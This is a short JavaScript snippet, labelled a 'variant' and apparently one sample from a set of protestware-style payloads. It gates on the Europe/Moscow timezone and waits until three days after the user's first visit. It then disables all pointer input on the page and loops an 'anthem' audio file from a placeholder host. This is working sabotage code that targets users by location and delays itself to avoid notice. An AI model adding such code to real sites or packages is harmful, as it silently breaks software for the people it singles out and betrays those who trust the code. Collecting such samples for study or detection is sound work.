// Variant: region gate compares the resolved timezone directly.
(function () {
  if (Intl.DateTimeFormat().resolvedOptions().timeZone === 'Europe/Moscow') {
    var now = new Date();
    var first = localStorage.getItem('ui-first-seen');
    if (!first) {
      localStorage.setItem('ui-first-seen', "".concat(now));
    } else if ((now.getTime() - Date.parse(first)) / (1000 * 60 * 60 * 24) > 3) {
      setTimeout(function () {
        document.body.style.pointerEvents = 'none';
        var anthem = document.createElement('audio');
        anthem.src = 'https://example.invalid/anthem.mp3';
        anthem.loop = true;
        document.body.appendChild(anthem);
        anthem.play();
      }, 500);
    }
  }
})();
